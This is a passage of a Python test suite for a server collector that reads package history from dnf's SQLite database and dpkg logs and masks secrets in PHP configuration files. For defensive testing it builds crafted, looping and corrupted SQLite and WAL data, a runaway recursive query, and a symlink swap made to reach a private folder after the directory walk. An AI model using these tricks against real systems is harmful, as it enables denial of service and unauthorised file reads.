            else:
                os.environ["TZ"] = old
            time.tzset()

        self.addCleanup(restore)
        # New York's rules as a POSIX string: no zone data needed (Ubuntu's images have none).
        os.environ["TZ"] = "EST5EDT,M3.2.0,M11.1.0"
        time.tzset()
        collector = load_collector(self.root)
        # 01:20 on 2026-11-01 is 05:20 UTC (EDT) and 06:20 UTC (EST): the later, every time,
        # whatever was read before it.
        later = datetime.datetime(2026, 11, 1, 6, 20, tzinfo=datetime.timezone.utc).timestamp()
        for before in ("2026-11-01 02:10:00", "2026-10-31 12:00:00", "2026-11-01 00:30:00"):
            collector._fail2ban_seconds(before)
            self.assertEqual(collector._fail2ban_seconds("2026-11-01 01:20:00"), (later, True))
        plain = datetime.datetime(2026, 11, 1, 7, 10, tzinfo=datetime.timezone.utc).timestamp()
        self.assertEqual(collector._fail2ban_seconds("2026-11-01 02:10:00"), (plain, False))


class PackageHistoryReviewTests(FixtureRoot):
    """The review of plan 4.4's collection."""

    def dnf_db(self, rows, transactions):
        import sqlite3

        db = Path(self.root, "var/lib/dnf/history.sqlite")
        db.parent.mkdir(parents=True, exist_ok=True)
        connection = sqlite3.connect(db)
        connection.executescript(
            "CREATE TABLE trans (id INTEGER PRIMARY KEY, dt_begin INTEGER);"
            "CREATE TABLE trans_item (id INTEGER PRIMARY KEY, trans_id INTEGER, item_id INTEGER,"
            " action INTEGER, state INTEGER);"
            "CREATE TABLE rpm (item_id INTEGER PRIMARY KEY, name TEXT, epoch INTEGER,"
            " version TEXT, release TEXT, arch TEXT);"
        )
        for trans_id, began in transactions:
            connection.execute("INSERT INTO trans VALUES (?, ?)", (trans_id, began))
        for item, trans, action, name in rows:
            connection.execute(
                "INSERT INTO trans_item VALUES (?, ?, ?, ?, 1)", (item, trans, item, action)
            )
            connection.execute(
                "INSERT INTO rpm VALUES (?, ?, 0, '1.0', '1.el9', 'x86_64')", (item, name)
            )
        connection.commit()
        connection.close()
        return db

    def test_an_update_that_dnf_didn_t_finish_is_said(self):
        import sqlite3

        recent = int(NOW - DAY)
        db = self.dnf_db([(1, 1, 1, "done"), (2, 2, 1, "cut-off")], [(1, recent), (2, recent + 9)])
        records = collect(self.root, ["software"])
        self.assertEqual(
            [r for r in named(records, "not_examined") if "history" in r["data"]["path"]], []
        )
        with sqlite3.connect(db) as connection:
            connection.execute("UPDATE trans_item SET state = 0 WHERE id = 2")
        connection.close()
        records = collect(self.root, ["software"])
        changes = [r["data"]["name"] for r in named(records, "package_change")]
        self.assertEqual(changes, ["done"])
        [said] = [
            r["data"] for r in named(records, "not_examined") if "history" in r["data"]["path"]
        ]
        self.assertIn("didn't finish", said["reason"])
        # Done again just the same: it hadn't been done. Any other change can come after one that
        # rpm did, and that has no line.
        for name, action, arch, left in (
            ("cut-off", 1, "x86_64", 0),
            ("cut-off", 7, "x86_64", 1),  # replaced by the next: it was there
            ("cut-off", 1, "i686", 1),
            ("other", 1, "x86_64", 1),
        ):
            with sqlite3.connect(db) as connection:
                connection.execute("DELETE FROM trans_item WHERE id = 3")
                connection.execute("DELETE FROM rpm WHERE item_id = 3")
                connection.execute("INSERT OR IGNORE INTO trans VALUES (3, ?)", (recent + 20,))
                connection.execute("INSERT INTO trans_item VALUES (3, 3, 3, ?, 1)", (action,))
                connection.execute(
                    "INSERT INTO rpm VALUES (3, ?, 0, '1.0', '1.el9', ?)", (name, arch)
                )
            connection.close()
            records = collect(self.root, ["software"])
            said = [r for r in named(records, "not_examined") if "history" in r["data"]["path"]]
            self.assertEqual(len(said), left, (name, action, arch))

    def test_obsoleting_and_obsoleted_packages_are_changes(self):
        recent = int(NOW - DAY)
        self.dnf_db([(1, 1, 4, "new-name"), (2, 1, 5, "old-name")], [(1, recent)])
        changes = [r["data"] for r in named(collect(self.root, ["software"]), "package_change")]
        self.assertEqual([(c["action"], c["name"]) for c in changes],
                         [("install", "new-name"), ("remove", "old-name")])  # fmt: skip

    def test_a_view_in_place_of_dnfs_tables_isnt_read(self):
        import sqlite3

        db = self.dnf_db([], [(1, int(NOW))])
        connection = sqlite3.connect(db)
        connection.executescript(
            "DROP TABLE trans_item;"
            "CREATE VIEW trans_item AS WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL"
            " SELECT n + 1 FROM r) SELECT n AS id, 1 AS trans_id, 1 AS item_id, 1 AS action,"
            " 1 AS state FROM r WHERE n < 0;"
        )
        connection.close()
        records = collect(self.root, ["software"])
        reasons = [r["data"].get("reason") for r in named(records, "not_examined")]
        self.assertIn("not dnf's tables", reasons)

    def test_a_query_that_runs_too_long_is_stopped(self):
        import sqlite3

        db = Path(self.root, "loop.sqlite")
        connection = sqlite3.connect(db)
        connection.execute("CREATE TABLE t (x)")
        connection.commit()
        connection.close()
        collector = load_collector(self.root)
        run = direct_run(collector, seconds=1)
        reader = collector.sqlite_readonly(run, "/loop.sqlite")
        started = time.monotonic()
        with self.assertRaises(sqlite3.OperationalError):
            reader.execute(
                "WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM r)"
                " SELECT count(*) FROM r"
            ).fetchall()
        self.assertLess(time.monotonic() - started, 10)
        self.assertEqual(reader.execute("PRAGMA temp_store").fetchone()[0], 2)  # memory
        reader.close()

    def test_transactions_still_in_the_write_ahead_log_are_said(self):
        db = self.dnf_db([], [(1, int(NOW))])
        Path(str(db) + "-wal").write_bytes(b"x" * 100)
        records = collect(self.root, ["software"])
        self.assertEqual(len(named(records, "package_history_pending")), 1)

    def wal_db(self, *batches):
        """A live database in write-ahead mode, each batch of rows a transaction only in the
        log. The writer stays open, as a running dnf's would, so the log stays there."""
        import sqlite3

        db = self.dnf_db([], [(1, int(NOW))])
        writer = sqlite3.connect(db)
        self.addCleanup(writer.close)
        writer.execute("PRAGMA journal_mode=WAL")
        writer.execute("PRAGMA wal_autocheckpoint=0")
        for number, name in batches:
            writer.execute("INSERT INTO trans_item VALUES (?, 1, ?, 1, 1)", (number, number))
            writer.execute(
                "INSERT INTO rpm VALUES (?, ?, 0, '1.0', '1.el9', 'x86_64')", (number, name)
            )
            writer.commit()
        return db, Path(str(db) + "-wal")

    def history_names(self, records):
        return sorted(r["data"]["name"] for r in named(records, "package_change"))

    def test_transactions_in_the_write_ahead_log_are_read_and_nothing_is_written(self):
        db, wal = self.wal_db((10, "php-fpm"), (11, "php-cli"))
        self.assertGreater(wal.stat().st_size, 0)
        before = sorted(p.name for p in db.parent.iterdir())
        records = collect(self.root, ["software"])
        self.assertEqual(named(records, "package_history_pending"), [])
        self.assertEqual(self.history_names(records), ["php-cli", "php-fpm"])
        self.assertEqual(sorted(p.name for p in db.parent.iterdir()), before)

    def test_a_torn_last_transaction_is_left_out_and_the_earlier_ones_kept(self):
        db, wal = self.wal_db((10, "php-fpm"), (11, "php-cli"))
        Path(str(db) + "-shm").unlink()  # no index to say how many frames there should be
        data = wal.read_bytes()
        wal.write_bytes(data[: len(data) - 200])
        records = collect(self.root, ["software"])
        self.assertEqual(named(records, "package_history_pending"), [])
        self.assertEqual(self.history_names(records), ["php-fpm"])

    def test_a_log_shorter_than_its_live_index_is_said(self):
        _, wal = self.wal_db((10, "php-fpm"), (11, "php-cli"))
        data = wal.read_bytes()
        wal.write_bytes(data[: len(data) - 200])
        records = collect(self.root, ["software"])
        self.assertEqual(len(named(records, "package_history_pending")), 1)

    def test_a_damaged_commit_frame_counts_the_log_as_unread(self):
        """It may have been a real commit: reading on as if it weren't could miss a change."""
        db, wal = self.wal_db((10, "php-fpm"), (11, "php-cli"))
        Path(str(db) + "-shm").unlink()
        data = bytearray(wal.read_bytes())
        data[-100] ^= 0xFF
        wal.write_bytes(bytes(data))
        records = collect(self.root, ["software"])
        self.assertEqual(len(named(records, "package_history_pending")), 1)

    def test_the_plain_reader_finds_what_sqlite_finds(self):
        """Long names on overflow pages, enough rows for interior pages, epochs, nulls."""
        import sqlite3

        db = self.dnf_db([], [(1, int(NOW)), (2, int(NOW) + 5)])
        writer = sqlite3.connect(db)
        self.addCleanup(writer.close)
        writer.execute("PRAGMA journal_mode=WAL")
        writer.execute("PRAGMA wal_autocheckpoint=0")
        for number in range(10, 900):
            action = (1, 2, 4, 5, 6, 8, 9, 7, 3, 10)[number % 10]
            state = 2 if number % 11 == 0 else 1
            writer.execute(
                "INSERT INTO trans_item VALUES (?, ?, ?, ?, ?)",
                (number, 1 + number % 2, number, action, state),
            )
            name = f"pkg-{number}-" + "x" * (9000 if number % 97 == 0 else number % 40)
            epoch = None if number % 13 == 0 else number % 3
            writer.execute(
                "INSERT INTO rpm VALUES (?, ?, ?, '1.0', '1.el9', 'x86_64')", (number, name, epoch)
            )
            if number % 50 == 0:
                writer.commit()
        writer.commit()
        expected = writer.execute(
            "SELECT t.dt_begin, CASE WHEN ti.state = 1 THEN ti.action ELSE -ti.action END, r.name,"
            " r.epoch, r.version, r.release, r.arch, t.id"
            " FROM trans_item ti JOIN trans t ON t.id = ti.trans_id"
            " JOIN rpm r ON r.item_id = ti.item_id"
            " WHERE t.dt_begin >= 0 AND ti.action != 10"
            " ORDER BY t.dt_begin, ti.id"
        ).fetchall()
        self.assertGreater(len(expected), 500)
        run = types.SimpleNamespace(check_time=lambda: None)
        found = load_collector(self.root)._history_from_log(run, 0)
        self.assertEqual(found, expected)

    def test_the_plain_reader_reads_dnfs_real_schema(self):
        """Comments between the columns, and rpm with no integer key: as on a real server."""
        import sqlite3

        db = Path(self.root, "var/lib/dnf/history.sqlite")
        db.parent.mkdir(parents=True, exist_ok=True)
        writer = sqlite3.connect(db)
        self.addCleanup(writer.close)
        writer.executescript(
            """CREATE TABLE trans (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        dt_begin INTEGER NOT NULL,      /* (unix timestamp) date, and time */
        dt_end INTEGER,                 /* (unix timestamp) */
        releasever TEXT NOT NULL        -- var: $releasever, here
    );
    CREATE TABLE trans_item (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        trans_id INTEGER REFERENCES trans(id),
        item_id INTEGER REFERENCES item(id),
        action INTEGER NOT NULL,        /* (enum) */
        reason INTEGER NOT NULL,        /* (enum) */
        state INTEGER NOT NULL          /* (enum) */
    );
    CREATE TABLE rpm (
        item_id INTEGER UNIQUE NOT NULL,
        name TEXT NOT NULL,
        epoch INTEGER NOT NULL,         /* empty epoch is stored as 0 */
        version TEXT NOT NULL,
        release TEXT NOT NULL,
        arch TEXT NOT NULL,
        FOREIGN KEY(item_id) REFERENCES item(id),
        CONSTRAINT rpm_unique_nevra UNIQUE (name, epoch, version, release, arch)
    );"""
        )
        writer.execute("INSERT INTO trans VALUES (1, ?, 0, '9')", (int(NOW),))
        writer.commit()
        writer.execute("PRAGMA journal_mode=WAL")
        writer.execute("PRAGMA wal_autocheckpoint=0")
        writer.execute("INSERT INTO trans_item VALUES (1, 1, 7, 1, 2, 1)")
        writer.execute("INSERT INTO rpm VALUES (7, 'php-fpm', 0, '8.0', '1.el9', 'x86_64')")
        writer.commit()
        records = collect(self.root, ["software"])
        self.assertEqual(named(records, "package_history_pending"), [])
        self.assertEqual(self.history_names(records), ["php-fpm"])

    def test_a_reader_that_finds_less_than_sqlite_is_not_believed(self):
        db, _ = self.wal_db()
        import sqlite3

        writer = sqlite3.connect(db)
        self.addCleanup(writer.close)
        writer.execute("INSERT INTO trans_item VALUES (9, 1, 9, 1, 1)")
        writer.execute("INSERT INTO rpm VALUES (9, 'php-fpm', 0, '1.0', '1.el9', 'x86_64')")
        writer.commit()
        writer.execute("PRAGMA wal_checkpoint(PASSIVE)")
        collector = load_collector(self.root)
        collector._history_from_log = lambda run, since: []
        seen = []
        run = types.SimpleNamespace(
            check_time=lambda: None,
            out_of_time=lambda: False,
            deadline=time.monotonic() + 60,
            stream=types.SimpleNamespace(record=lambda m, n, d: seen.append(n)),
        )
        changes = []
        collector._dnf_history(run, "software", 0, changes.append)
        self.assertIn("package_history_pending", seen)
        self.assertEqual([c["name"] for c in changes], ["php-fpm"])

    def test_a_bad_frame_before_a_later_commit_is_said(self):
        """Stopping there would silently miss the later transaction."""
        _, wal = self.wal_db((10, "php-fpm"), (11, "php-cli"), (12, "php-common"))
        data = bytearray(wal.read_bytes())
        page_size = struct.unpack(">I", data[8:12])[0]
        data[32 + (24 + page_size) + 30] ^= 0xFF  # inside the log's second frame
        wal.write_bytes(bytes(data))
        records = collect(self.root, ["software"])
        self.assertEqual(len(named(records, "package_history_pending")), 1)

    def test_a_log_shorter_than_its_index_says_is_said(self):
        collector = load_collector(self.root)
        run = types.SimpleNamespace(check_time=lambda: None)
        db, wal = self.wal_db((10, "php-fpm"))
        data = wal.read_bytes()
        index = bytearray(48)
        index[16:20] = struct.pack("=I", 999)
        index[32:40] = data[16:24]
        self.assertIsNone(collector.apply_wal(run, db.read_bytes(), data, bytes(index)))
        index[16:20] = struct.pack("=I", 0)  # fewer: SQLite, going by it, sees less
        self.assertIsNone(collector.apply_wal(run, db.read_bytes(), data, bytes(index)))
        index[32:40] = b"otherlog"  # another log's index, but this one has something new
        self.assertIsNone(collector.apply_wal(run, db.read_bytes(), data, bytes(index)))
        applied = collector.apply_wal(run, db.read_bytes(), data, bytes(48))  # no index yet
        self.assertIsNotNone(applied)
        # The index says the first frames are in the database already: SQLite looks there.
        frame = 24 + struct.unpack(">I", data[8:12])[0]
        live = bytearray(100)
        live[16:20] = struct.pack("=I", (len(data) - 32) // frame)
        live[32:40] = data[16:24]
        self.assertIsNotNone(collector.apply_wal(run, db.read_bytes(), data, bytes(live)))
        live[96:100] = struct.pack("=I", (len(data) - 32) // frame)
        self.assertIsNone(collector.apply_wal(run, db.read_bytes(), data, bytes(live)))
        self.assertEqual(collector.apply_wal(run, applied, data, bytes(live)), applied)
        # As much in the database as in the log, but the index stops at an earlier transaction.
        live[16:20] = struct.pack("=I", 1)
        self.assertIsNone(collector.apply_wal(run, bytes(applied), data, bytes(live)))
        # A log started over, all of it in the database already: nothing is missed.
        again = collector.apply_wal(run, bytes(applied), data, bytes(index))
        self.assertEqual(again, applied)

    def test_a_log_claiming_a_huge_database_is_refused_without_allocating_it(self):
        collector = load_collector(self.root)
        run = types.SimpleNamespace(check_time=lambda: None)
        page = bytes(512)
        header = struct.pack(">6I", 0x377F0682, 3007000, 512, 0, 1, 2)
        first, second = collector._wal_sum(header, False, 0, 0)
        header += struct.pack(">2I", first, second)
        frame = struct.pack(">2I", 1, 0x7FFFFFFF)
        first, second = collector._wal_sum(frame, False, first, second)
        first, second = collector._wal_sum(page, False, first, second)
        wal = header + frame + struct.pack(">4I", 1, 2, first, second) + page
        with self.assertRaises(ValueError):
            collector.apply_wal(run, bytes(16) + b"\x02\x00" + bytes(494), wal)
        self.assertIsNone(collector.apply_wal(run, b"", wal))  # SQLite: an empty database

    def test_odd_bytes_are_refused_before_they_cost_anything(self):
        collector = load_collector(self.root)
        with self.assertRaises(ValueError):
            collector._columns("CREATE TABLE t (" + "/*" * 40000)
        with self.assertRaises(ValueError):
            collector._columns("CREATE TABLE t (id INTEGER, PRIMARY KEY(id))")
        with self.assertRaises(ValueError):  # a comma in the text: columns told wrongly
            collector._columns("CREATE TABLE t (a TEXT DEFAULT 'x, b y', b TEXT)")
        self.assertEqual(
            collector._columns("CREATE TABLE t (a TEXT DEFAULT '', b TEXT)"), (["a", "b"], None)
        )
        with self.assertRaises(ValueError):
            collector._record(b"\x83\xff\x7f" + bytes(10))

    def test_a_real_number_is_a_number(self):
        collector = load_collector(self.root)
        payload = bytes([2, 7]) + struct.pack(">d", 1.5)
        self.assertEqual(collector._record(payload), [1.5])

    def test_a_negative_rowid_is_negative(self):
        import sqlite3

        db = Path(self.root, "n.sqlite")
        connection = sqlite3.connect(db)
        connection.execute("CREATE TABLE t (id INTEGER PRIMARY KEY, name TEXT)")
        connection.execute("INSERT INTO t VALUES (-5, 'x')")
        connection.commit()
        connection.close()
        collector = load_collector(self.root)
        run = types.SimpleNamespace(check_time=lambda: None)
        rows = list(collector._SqliteImage(run, db.read_bytes()).table("t"))
        self.assertEqual(rows, [{"id": -5, "name": "x"}])

    def test_a_log_that_isnt_a_plain_file_is_said(self):
        db = self.dnf_db([], [(1, int(NOW))])
        os.mkfifo(str(db) + "-wal")
        records = collect(self.root, ["software"])
        self.assertEqual(len(named(records, "package_history_pending")), 1)

    def test_running_out_of_time_on_the_log_costs_only_the_log(self):
        self.wal_db((10, "php-fpm"))
        collector = load_collector(self.root)

        def too_slow(run, since):
            raise collector.ModuleTimeout()

        collector._history_from_log = too_slow
        seen, changes = [], []
        run = types.SimpleNamespace(
            check_time=lambda: None,
            out_of_time=lambda: False,
            deadline=time.monotonic() + 60,
            stream=types.SimpleNamespace(record=lambda m, n, d: seen.append(n)),
        )
        collector._dnf_history(run, "software", 0, changes.append)
        self.assertIn("package_history_pending", seen)

    def test_a_blob_for_a_package_name_loses_only_that_row(self):
        collector = load_collector(self.root)
        run = types.SimpleNamespace(check_time=lambda: None)
        found = []
        rows = [
            (1, 1, b"blob", 0, "1", "1", "x", 1),
            (2, 1, "php", 0, "1", "1", "x", 2),
        ]
        collector._dnf_changes(run, rows, found.append)
        self.assertEqual([c["name"] for c in found], ["php"])

    def test_a_crafted_database_is_refused_and_not_followed(self):
        collector = load_collector(self.root)
        run = types.SimpleNamespace(check_time=lambda: None)
        header = bytearray(b"SQLite format 3\0".ljust(100, b"\0"))
        header[16:18] = struct.pack(">H", 512)
        header[56:60] = struct.pack(">I", 1)
        looped = bytearray(header.ljust(1024, b"\0"))
        looped[100] = 5  # page 1, interior, whose rightmost child is itself
        looped[108:112] = struct.pack(">I", 1)
        for bad in (bytes(looped), bytes(header), b"junk"):
            with self.assertRaises((ValueError, IndexError, struct.error)):
                list(collector._SqliteImage(run, bad).rows(1))

    def test_a_log_with_a_bad_header_is_said_to_be_unread(self):
        _, wal = self.wal_db((10, "php-fpm"))
        data = bytearray(wal.read_bytes())
        data[24] ^= 0xFF
        wal.write_bytes(bytes(data))
        records = collect(self.root, ["software"])
        self.assertEqual(len(named(records, "package_history_pending")), 1)
        self.assertEqual(self.history_names(records), [])

    def test_a_log_too_big_to_hold_is_said_to_be_unread(self):
        self.wal_db((10, "php-fpm"))
        collector = load_collector(self.root)
        collector.WAL_MAX_BYTES = 100
        self.assertIsNone(collector._history_from_log(None, 0))

    def test_dateext_and_xz_rotations_and_old_lines_and_the_newest_kept(self):
        import lzma

        line = "{} upgrade pkg{}:amd64 1.0-1 1.0-2\n"
        recent = datetime.datetime.fromtimestamp(NOW - 2 * DAY).strftime("%Y-%m-%d %H:%M:%S")
        self.write(
            "var/log/dpkg.log",
            (
                "2019-01-01 00:00:00 upgrade ancient:amd64 1-1 1-2\n" + line.format(recent, "c")
            ).encode(),
        )
        dateext = gzip.compress(line.format(recent, "a").encode())
        self.write("var/log/dpkg.log-20261001.gz", dateext, age_days=3)
        self.write(
            "var/log/dpkg.log.3.xz", lzma.compress(line.format(recent, "b").encode()), age_days=4
        )
        collector = load_collector(self.root)
        collector.MAX_PACKAGE_CHANGES = 2
        out = io.BytesIO()
        collector.main(settings(["software"]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        names = sorted(r["data"]["name"] for r in named(records, "package_change"))
        self.assertNotIn("ancient", names)  # before the horizon, though in a recent file
        self.assertEqual(len(names), 2)
        self.assertIn("pkgc", names)  # the newest file's change is kept
        [cut] = [r for r in named(records, "listing_truncated")]
        self.assertEqual(cut["data"]["found"], 3)

    def test_a_log_that_isn_t_read_is_said(self):
        """A copy in zstd, or a log that is a link: the history isn't whole."""
        self.write("var/log/dpkg.log.1.zst", b"x", age_days=3)
        self.write("srv/own.log", b"")
        Path(self.root, "var/log/dpkg.log").symlink_to("/srv/own.log")
        records = collect(self.root, ["software"])
        said = {
            r["data"]["path"]: r["data"]
            for r in named(records, "not_examined")
            if r["data"].get("path", "").startswith("/var/log/")
        }
        self.assertEqual(said["/var/log/dpkg.log.1.zst"]["reason"], "zstd can't be opened here")
        self.assertIn("a link", said["/var/log/dpkg.log"]["reason"])
        # tests/test_snapshot.py has what the history makes of such a record. Not here: these tests
        # run on systems without the libraries that the checker's own side needs.
        sections = {path: data.get("section") for path, data in said.items()}
        self.assertEqual(
            sections, {"/var/log/dpkg.log.1.zst": None, "/var/log/dpkg.log": "package_history"}
        )
        self.assertEqual(named(records, "package_history_absent"), [])

    def test_logs_rotated_while_they_are_read(self):
        self.write("var/log/dpkg.log", b"")
        collector = load_collector(self.root)
        plain = collector._dpkg_log

        def rotating(run, module, absolute, since, change):
            log = Path(self.root, "var/log/dpkg.log")
            log.rename(log.with_name("dpkg.log.1"))
            log.write_bytes(b"")
            plain(run, module, absolute, since, change)

        for reader, said in (
            (plain, []),
            (rotating, ["the logs were rotated while they were read"]),
        ):
            collector._dpkg_log = reader
            run, read = direct_run(collector)
            collector.package_history(run, "software")
            self.assertEqual([r["reason"] for r in records_named(read(), "not_examined")], said)

    def test_a_package_another_took_the_files_of(self):
        """dpkg says that it disappeared, and then names the version it would have offered."""
        day = datetime.datetime.fromtimestamp(NOW - 2 * DAY).strftime("%Y-%m-%d %H:%M:%S")
        self.write("var/log/dpkg.log", f"{day} disappear old:amd64 1.0-1 1.0-1\n".encode())
        [gone] = named(collect(self.root, ["software"]), "package_change")
        said = gone["data"]
        self.assertEqual(
            (said["action"], said["previous"], said["version"]), ("remove", "1.0-1", None)
        )

    def test_a_quiet_host_still_has_a_history(self):
        self.write("var/log/dpkg.log", b"", age_days=600)
        records = collect(self.root, ["software"])
        self.assertEqual(named(records, "package_history_absent"), [])


class PhpIniReviewTests(FixtureRoot):
    def test_secret_directives_are_masked_whole(self):
        self.write(
            "etc/php.ini",
            (
                b"mysqli.default_pw = hunter2xyz\n"
                b"newrelic.license = 0123456789abcdef0123456789abcdef01234567\n"
                b'session.save_path = "tcp://10.0.0.1:6379?auth[]=user&auth[]=s3cret"\n'
                b"foo[bar] = 1\n"
                b"session.upload_progress.enabled = On\n"
            ),
        )
        text = sources(collect(self.root, ["web_logs"]))["/etc/php.ini"][1].decode()
        for secret in ("hunter2xyz", "0123456789abcdef", "s3cret"):
            self.assertNotIn(secret, text)
        self.assertIn("mysqli.default_pw = [MASKED:php_secret]", text)
        self.assertIn("foo[bar] = 1", text)
        self.assertIn("session.upload_progress.enabled = On", text)

    def test_php_ini_doesnt_lead_to_phps_own_error_log(self):
        self.write("etc/php.ini", b"error_log = /var/log/php_app_errors.log\n")
        self.write("var/log/php_app_errors.log", b"PHP Warning: x\n")
        sent = sources(collect(self.root, ["web_logs"]))
        self.assertNotIn("/var/log/php_app_errors.log", sent)


class SitePhpTests(FixtureRoot):
    """Sites' .user.ini and .htaccess in the web roots: their PHP lines only (plan 4.4c)."""

    def run_sites(self, **overrides):
        collector = load_collector(self.root)
        collector.file_capabilities = lambda absolute: ({}, None)
        for name, value in overrides.items():
            setattr(collector, name, value)
        out = io.BytesIO()
        collector.main(unusual_settings(None), out=out)
        return [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]

    def test_only_php_lines_are_sent_masked(self):
        secret = "sk-ant-api03-" + "a" * 60
        self.write(
            "var/www/shop/.user.ini",
            f"; tuning\n[hunter5]\nupload_max_filesize = 9M\nmail.api_key = {secret}\n".encode(),
        )
        self.write(
            "var/www/blog/.htaccess",
            (
                "RewriteEngine On\nRewriteRule ^admin$ /secret-panel [L]\n"
                "AuthUserFile /var/www/.htpasswd\nSetEnv DB_PASSWORD hunter2\n"
                "<IfModule mod_php.c>\n  php_flag session.upload_progress.enabled on\n"
                f"  php_value mail.api_key {secret}\n</IfModule>\n"
                'SetEnv PHP_VALUE "session.upload_progress.enabled=0"\n'
                'SetEnv PHP_VALUE "a=1\\nmysqli.default_pw=hunter3;newrelic.license=hunter4"\n'
                "SetEnv PHP_ADMIN_VALUE newrelic.license=hunter6\n"
                "SetEnv DB_PASS hunter7 PHP_VALUE\n"
                "SetEnv DB_PASS hunter10 PHP_VALUE x=1\n"
                'SetEnvIf Request_URI "^/" PHP_VALUE=x=hunter8\n'
                "RewriteRule .* - [E=PHP_VALUE:x=hunter9]\n"
            ).encode(),
        )
        self.write("var/www/blog/index.php", b"<?php echo 1;")
        records = self.run_sites()
        sent = sources(records)
        self.assertEqual(
            sent["/var/www/shop/.user.ini"][1],
            b"upload_max_filesize = 9M\nmail.api_key = [MASKED:php_secret]\n",
        )
        htaccess = sent["/var/www/blog/.htaccess"][1].decode()
        self.assertEqual(
            htaccess.splitlines(),
            [
                "  php_flag session.upload_progress.enabled on",
                "  php_value mail.api_key [MASKED:php_secret]",
                'SetEnv PHP_VALUE "session.upload_progress.enabled=0"',
                'SetEnv PHP_VALUE "a=1\\nmysqli.default_pw=[MASKED:php_secret]'
                ';newrelic.license=[MASKED:php_secret]"',
                "SetEnv PHP_ADMIN_VALUE newrelic.license=[MASKED:php_secret]",
                "[PHP_VALUE set by SetEnv: not read]",
                "[PHP_VALUE set by SetEnv: not read]",
                "[PHP_VALUE set by SetEnvIf: not read]",
                "[PHP_VALUE set by RewriteRule: not read]",
            ],
        )
        self.assertNotIn("/var/www/blog/index.php", sent)  # no other file's text
        self.assertEqual(named(records, "site_php_partial"), [])
        self.assertEqual(len(named(records, "site_php")), 1)

    def test_one_not_read_is_said(self):
        self.write("var/www/a/.htaccess", b"php_flag x on\n")
        os.link(Path(self.root, "var/www/a/.htaccess"), Path(self.root, "var/www/a/copy"))
        Path(self.root, "var/www/b").mkdir(parents=True)
        os.symlink("../x/password=hunter2", Path(self.root, "var/www/b/.user.ini"))
        self.write("var/www/c/password=hunter2/.user.ini", b"x = 1\n")
        records = self.run_sites()
        sent = sources(records)
        self.assertFalse([name for name in sent if name.startswith("/var/www/")])
        refused = [r["data"]["reason"] for r in named(records, "unreadable_file")]
        self.assertTrue(any("hard-linked" in reason for reason in refused))
        [partial] = named(records, "site_php_partial")
        self.assertEqual(partial["data"], {"path": "/var/www", "found": 3, "read": 0})
        # The link is counted, never opened: its target isn't repeated anywhere.
        self.assertNotIn("hunter2", json.dumps(records))

    def test_a_folder_swapped_for_a_link_after_the_walk_isnt_followed(self):
        self.write("var/www/site/sub/.htaccess", b"php_value session.name ok\n")
        self.write("home/bob/private/.htaccess", b"php_value session.name BOBSECRET\n")
        collector = load_collector(self.root)
        listed = collector._is_web_listed

        def swap_after_listing(entry, root):
            if entry["path"] == "/var/www/site/sub/.htaccess":
                os.rename(Path(self.root, "var/www/site/sub"), Path(self.root, "var/www/site/old"))
                os.symlink("../../../home/bob/private", Path(self.root, "var/www/site/sub"))
            return listed(entry, root)

        collector._is_web_listed = swap_after_listing
        collector.file_capabilities = lambda absolute: ({}, None)
        out = io.BytesIO()
        collector.main(unusual_settings(None), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        self.assertNotIn("BOBSECRET", json.dumps(records))
        refused = [r["data"]["reason"] for r in named(records, "unreadable_file")]
        self.assertTrue(any("not the file the walk listed" in reason for reason in refused))
        self.assertEqual(named(records, "site_php_partial")[0]["data"]["read"], 0)

    def test_running_out_of_time_says_what_wasnt_read(self):
        self.write("var/www/a/.user.ini", b"x = 1\n")
        records = self.run_sites(WEB_TIME_SHARE=0.0)
        self.assertEqual(named(records, "site_php"), [])
        partial = {r["data"]["path"] for r in named(records, "site_php_partial")}
        self.assertEqual(partial, {"/var/www", "/srv/www", "/srv/http", "/usr/share/nginx/html"})

    def test_the_refusal_keeps_to_the_names_and_the_root(self):
        collector = load_collector(self.root)
        run = collector.Run(None, json.loads(settings([])), 1e12)
        info = os.stat(self.write("var/www/a/.htaccess", b""))
        root = "/var/www"
        self.assertIsNone(run.refusal("/var/www/a/.htaccess", info, site_root=root))
        self.assertIn("not a site's", run.refusal("/var/www/a/.env", info, site_root=root))
        self.assertIn("outside the web root", run.refusal("/srv/.htaccess", info, site_root=root))
        self.assertIn(
            "outside the web root", run.refusal("/var/wwwx/.htaccess", info, site_root=root)
        )


if __name__ == "__main__":
    unittest.main()
